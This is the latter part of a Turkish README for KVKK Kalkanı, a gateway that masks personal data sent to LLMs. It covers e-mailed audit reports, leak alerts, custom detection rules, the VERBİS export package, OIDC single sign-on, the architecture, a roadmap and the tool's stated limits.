Her hafta ya da ay bitince o dönemin denetim raporu (HTML, CSV, Markdown) arşiv klasörüne yazılır ve e-postayla gönderilir. Arşivdeki raporlar panelin **Denetim raporu** sayfasında listelenir; `arsiv_ay` aydan eskiler silinir.

```yaml
eposta:
  sunucu: smtp.sirket.com:587
  kullanici_env: KALKAN_SMTP_KULLANICI
  parola_env: KALKAN_SMTP_PAROLA
  gonderen: "KVKK Kalkanı <kalkan@sirket.com>"
rapor:
  siklik: aylik              # haftalik | aylik
  alicilar: [kvkk@sirket.com]
  arsiv: kalkan-arsiv
  arsiv_ay: 12
```

- E-posta gövdesinde yalnız sayılar var (istek, maskelenen, engellenen, buluta maskesiz giden, zincir durumu); rapor ekte. Raporlar ham kişisel veri içermez.
- SMTP bağlantısı STARTTLS ya da 465 portunda TLS ile şifrelenir; şifre sunmayan uzak sunucuya gönderilmez. Parola politika dosyasına değil ortam değişkenine yazılır.
- Hangi dönemin gönderildiği denetim kaydının yanındaki `.rapor-durum.json` dosyasında tutulur: yeniden başlatma bir dönemi tekrarlamaz ya da atlamaz. Gönderim başarısızsa bir saat sonra yeniden denenir.

### Sızıntı uyarıları (Ekip)

Bir istek engellenince, kişisel veri buluta maskelenmeden gidince ya da prompt injection görülünce uyarı gönderilir. Olaylar dakikada bir toplanır ve tek mesaj olur; bir saldırı yüzlerce bildirim üretmez.

```yaml
uyari:
  alicilar: [guvenlik@sirket.com]          # eposta bölümü gerekir
  slack_webhook_env: KALKAN_SLACK_WEBHOOK  # Slack "Incoming Webhook" adresi
  teams_webhook_env: KALKAN_TEAMS_WEBHOOK  # Teams "Workflows" webhook adresi
  olaylar: [engel, acik, enjeksiyon]       # boşsa hepsi
```

- Uyarıda zaman, hedef, olay türü ve politikanın gerekçesi (ör. `engellenen veri: TCKN`) yazar. **Değer ya da parmak izi yazmaz.**
- Webhook adresleri gizli belirteç taşıdığı için politika dosyasına değil ortam değişkenine konur; yalnız `https://` kabul edilir.
- Hem ağ geçidi hem `kalkan mcp-sar` uyarı gönderir.

### Birden çok ağ geçidi, tek panel (Ekip)

Şubelerde ya da ekiplerde ayrı ağ geçitleri çalışıyorsa, biri merkezi panel olur ve diğerlerinin özetini **Genel bakış** sayfasında tablo olarak gösterir: istek, maskelenen, engellenen, buluta maskesiz giden, zincir durumu.

```yaml
ag_gecitleri:
  - ad: ankara
    url: https://kalkan-ankara.sirket.local:8787
    anahtar_env: KALKAN_ANKARA_ANAHTARI   # ankara'nın KALKAN_ERISIM_ANAHTARI değeri
```

- Her ağ geçidi özetini `GET /kalkan/api/ozet` adresinde, yalnız `X-Kalkan-Anahtar` başlığında erişim anahtarı gelirse verir. Anahtar tanımlı değilse kimseye vermez.
- Gelen yalnız sayılardır; değer, parmak izi ya da istek içeriği gelmez.
- Lisanstaki ağ geçidi sayısı (merkezi panel dahil) kadar ağ geçidi sorulur; fazlası tabloda "lisans" olarak görünür.
- Uzak adres `https://` olmalı; `http://` ile anahtar açık ağda gider.

### Kuruma özel kurallar ve sözlükler (Kurumsal)

Yerleşik dedektörlerin bilmediği verileri (müşteri numarası, sözleşme numarası, proje kod adı, gizli ürün adı) kendi desenleriniz ve sözlüklerinizle yakalayın:

```yaml
ozel_kurallar:
  - ad: MUSTERI_NO           # token adı: [MUSTERI_NO_1]
    kategori: kisisel        # kisisel | ozel_nitelikli | sir
    desen: 'MUS-\d{8}'
  - ad: PROJE
    kategori: sir
    sozluk: [Atlas, Mavi Işık]
    sozluk_dosyasi: projeler.txt
```

- Bulgu, kategorisi için seçilen eylemi alır: maskelenir, engellenir ya da yerel modele gider. Maskelenen değer cevapta geri çevrilir.
- Sözlükte büyük/küçük harf ve ı/i farkı gözetilmez; çok kelimeli ifadeler eşleşir, ama satır sonunu aşmaz. 200.000 ifadeye kadar.
- Desen bir RE2 düzenli ifadesidir; kelimenin ortasında eşleşmez. Tam genişlikli rakam ve görünmez karakter hileleri burada da işe yaramaz.
- Özel bulgu yerleşik bir bulguyla çakışırsa uzun olan kazanır; eşitse yerleşik olan. Gevşek bir desen bir TCKN'yi başka türe çeviremez.
- Panelin **Politika** sayfasında kuralların adı ve kategorisi görünür; desen ve sözlük içeriği gösterilmez.

### VERBİS dışa aktarım paketi (Kurumsal)

Ağ geçidinin gördüğü ve yaptığı işlemleri VERBİS kaydının bölümlerine göre düzenler:

```bash
kalkan denetim verbis -bas 2026-01-01 -son 2026-12-31 -cikti kalkan-verbis.zip
```

Panelde **Denetim raporu** sayfasındaki **VERBİS paketini indir** düğmesi aynı paketi seçili dönem için verir. ZIP içinde:

| Dosya | İçerik |
|---|---|
| `verbis-ozet.html` | Yazdırılabilir özet (tarayıcıdan PDF) |
| `veri-kategorileri.csv` | VERBİS veri kategorileri (Kimlik, İletişim, Finans, Sağlık Bilgileri…): bulunan, maskelenen, engellenen, yerel modele ve buluta maskesiz giden |
| `alicilar-ve-aktarimlar.csv` | Her model hedefi: alıcı grubu, sağlayıcı, tahmini ülke, maskesiz giden kategoriler (yurt dışı aktarım için) |
| `teknik-ve-idari-tedbirler.csv` | Ayarlardan çıkarılan tedbirler ve kanıtı (maskeleme, değiştirilemez kayıt, şifreli kasa, roller, erişim anahtarı, TLS) |
| `verbis.json` | Aynısı, makine okunur |
| `denetim-raporu.html` | Aynı dönemin denetim raporu |

Paket bir başvuru değil, taslak ve kanıttır: VERBİS'e ne girileceğine veri sorumlusu karar verir. Kategori eşlemeleri ve ülke tahminleri öneridir. Pakette kişisel veri ya da parmak izi yoktur.

### Tek oturum açma, OIDC (Kurumsal)

Panele kurumun kimlik sağlayıcısıyla girilir: Microsoft Entra ID (Azure AD), Google Workspace, Okta, Keycloak, ADFS ve OpenID Connect destekleyen diğerleri.

```yaml
sso:
  saglayici: https://login.microsoftonline.com/<kiracı-id>/v2.0
  istemci_id: 00000000-0000-0000-0000-000000000000
  istemci_sir_env: KALKAN_SSO_SIR          # gizli istemci için
  donus_adresi: https://kalkan.sirket.local:8787/panel/sso/donus
  yoneticiler: [ayse@sirket.com, grup:kalkan-yoneticileri]
  izleyiciler: [alan:sirket.com]           # sirket.com adresli herkes
  grup_talebi: groups                      # varsayılan
  oturum_saat: 8                           # varsayılan
```

1. Kimlik sağlayıcıda bir "web uygulaması" kaydı açın; yönlendirme adresi olarak `donus_adresi` değerini girin.
2. Rol kuralları üç biçimde yazılır: e-posta adresi, `alan:<alan adı>` ya da `grup:<değer>` (grup talebindeki kimlik ya da ad). Önce yönetici kuralları denenir; hiçbirine uymayan kullanıcı giremez.
3. `kalkan baslat -panel -tls-sertifika … -tls-anahtar …` ile başlatın. Panel açılınca sağlayıcının giriş sayfasına gider; durum satırında **Çıkış** düğmesi çıkar.

Güvenlik:
- Yetkilendirme kodu akışı, PKCE (S256), çereze bağlı `state` (giriş CSRF'ine karşı) ve `nonce`. ID token yalnız RS256 ya da ES256 ile, sağlayıcının JWKS'indeki anahtarla imzalıysa ve `iss`, `aud`, `exp`, `nonce` tutuyorsa kabul edilir. Sağlayıcı anahtar değiştirirse JWKS yeniden okunur.
- Sağlayıcı ve uç noktaları `https` olmalı. `email_verified: false` olan e-posta kurallarda kullanılmaz. Entra ID'de `saglayici` kiracıya özel olmalı (`common` değil); yoksa başka kiracıların kullanıcıları `alan:` kuralına uyabilir.
- Oturum çerezi `HttpOnly`, `SameSite=Lax`, HTTPS'te `Secure`; sunucuda yalnız özeti tutulur. Program yeniden başlayınca herkes yeniden girer.
- Kullanıcı dosyasındaki (`kalkan kullanici`) hesaplar parolayla girmeye devam eder: sağlayıcı çökerse acil durum girişi.
- SAML desteklenmez; SAML kullanan kurumların çoğunun sağlayıcısı OIDC de sunar.

Bugün indirilen program Topluluk sürümüdür ve korumanın tamamını içerir; Ekip ve Kurumsal özellikleri lisans dosyasıyla açılır.

## Mimari

```
cmd/kalkan          CLI: baslat, tara, mcp-sar, kasa, denetim, olc, lisans, saglik, kullanici
cmd/kalkan-lisans   lisans üretme aracı (yalnız satıcı kullanır, dağıtılmaz)
internal/detect     tespit motoru (checksum doğrulamalı) + Türkçe ad/soyad/il sözlükleri
internal/vault      geri alınabilir maskeleme, streaming, oturumlar, şifreli kasa
internal/policy     YAML politika ve karar
internal/audit      hash zincirli denetim kaydı
internal/bench      TR-PII-Bench ölçüm motoru
bench/              test seti, şablonlar, üretici ve sonuçlar
internal/proxy      OpenAI ve Anthropic uyumlu ağ geçidi (JSON + SSE)
internal/mcpwrap    MCP sarmalayıcı (stdio JSON-RPC)
internal/panel      gömülü yerel web paneli (/panel/)
internal/anahtar    paroladan anahtar türetme (PBKDF2), taşınabilir kullanım için
internal/lisans     Ed25519 imzalı lisans dosyası (Ekip, Kurumsal), çevrimdışı doğrulama
internal/kullanici  panel kullanıcıları ve roller (Ekip)
internal/eposta     şifreli SMTP gönderici (rapor ve uyarı e-postaları)
internal/zamanli    dönem sonu raporu: arşiv ve e-posta (Ekip)
internal/uyari      sızıntı uyarıları: e-posta, Slack, Teams (Ekip)
internal/verbis     VERBİS dışa aktarım paketi (Kurumsal)
internal/sso        OpenID Connect ile tek oturum açma (Kurumsal)
```

## Yol haritası

- [x] Checksum doğrulamalı tespit motoru
- [x] Geri alınabilir maskeleme + streaming
- [x] YAML politika, yerel/bulut yönlendirme
- [x] Hash zincirli denetim kaydı
- [x] OpenAI uyumlu proxy
- [x] Sözlük tabanlı Türkçe NER: bağlamsız isim ve adres tespiti
- [x] Gömülü, saf Go istatistiksel ad tanıyıcı
- [x] Anthropic Messages API (Claude Code), streaming ve araç çağrıları
- [x] MCP sarmalayıcı: sonuçları maskeler, argümanları geri çevirir, dolaylı enjeksiyonu işaretler
- [x] Maskeleme kasasının diskte şifreli tutulması (AES-256-GCM, kripto-imha)
- [x] **TR-PII-Bench v1**: açık, yeniden üretilebilir Türkçe PII test seti ve `kalkan olc`
- [x] Elle yazılmış bağımsız ad seti (TR-NER-Elle v1, küçük)
- [x] Karma gerçekçi test seti (TR-Gerçekçi v1) ve Presidio karşılaştırması
- [x] Türkçe prompt injection ölçümü (TR-PI, eğitim/sınama ayrımıyla) ve genişletilmiş enjeksiyon kuralları
- [x] Dış kaynaklı iki set: turkish-wikiNER (gerçek metin) ve neonredact-tr
- [ ] Dışarıdan katkıyla, gerçek iş metinlerinden etiketlenmiş test seti (rehber hazır: [`bench/KATKI.md`](bench/KATKI.md))
- [x] Hazır programlar: Windows, macOS, Linux (amd64 + arm64), sağlama toplamlı
- [x] Denetim raporu: Markdown, HTML (yazdır → PDF), CSV
- [x] Gömülü yerel web paneli: canlı özet, metin deneme, politika, rapor indirme
- [x] Panelden politika düzenleme (yeniden başlatmadan, denetim kayıtlı)
- [x] Ekip: kullanıcılar ve roller, rapor e-postası ve arşivi, sızıntı uyarıları, birden çok ağ geçidi tek panel
- [x] Kurumsal: kuruma özel kurallar ve sözlükler, VERBİS dışa aktarım paketi, tek oturum açma (OIDC)
- [ ] Tek kelimelik ve yabancı adlarda daha yüksek duyarlılık (yanlış alarmı artırmadan)

## Sınırlar

- Bağlamsız isim tespiti sözlük (~370 ad, ~200 soyadı) ve gömülü modele dayanır. Gerçek Vikipedi cümlelerinde (turkish-wikiNER test) kişi adlarının ~%61'i bulunur; tek kelimelik ve yabancı adların bir kısmı kaçar, kişisiz cümlelerin ~%5'inde bir sözcük yanlışlıkla ad sayılır. Sözlükler `internal/detect/sozluk/` altında, PR ile genişletilebilir.
- Özel nitelikli veri anahtar kelimeyle sinyallenir; bu bilinçli olarak temkinlidir ve yanlış alarm verebilir.
- KVKK Kalkanı **KVKK uyumunu garanti etmez**; uyuma yardımcı olan teknik bir önlemdir.

## Güvenlik açığı bildirimi

Açıkları herkese açık konu olarak değil, GitHub'ın özel bildirimiyle ya da e-postayla bildirin: [SECURITY.md](SECURITY.md).

## Lisans

MIT

Kod MIT lisanslıdır. Gömülü ad modeli (`internal/detect/model/kisi.ner`) ve `internal/detect/sozluk/yaygin.txt` ise [BTX24/turkish-privacy-pii-ner](https://huggingface.co/datasets/BTX24/turkish-privacy-pii-ner) (CC-BY-4.0) ve [turkish-nlp-suite/turkish-wikiNER](https://huggingface.co/datasets/turkish-nlp-suite/turkish-wikiNER) (CC BY-SA 4.0) verilerinden türetilmiştir; bu iki dosya **CC BY-SA 4.0** ile lisanslıdır.
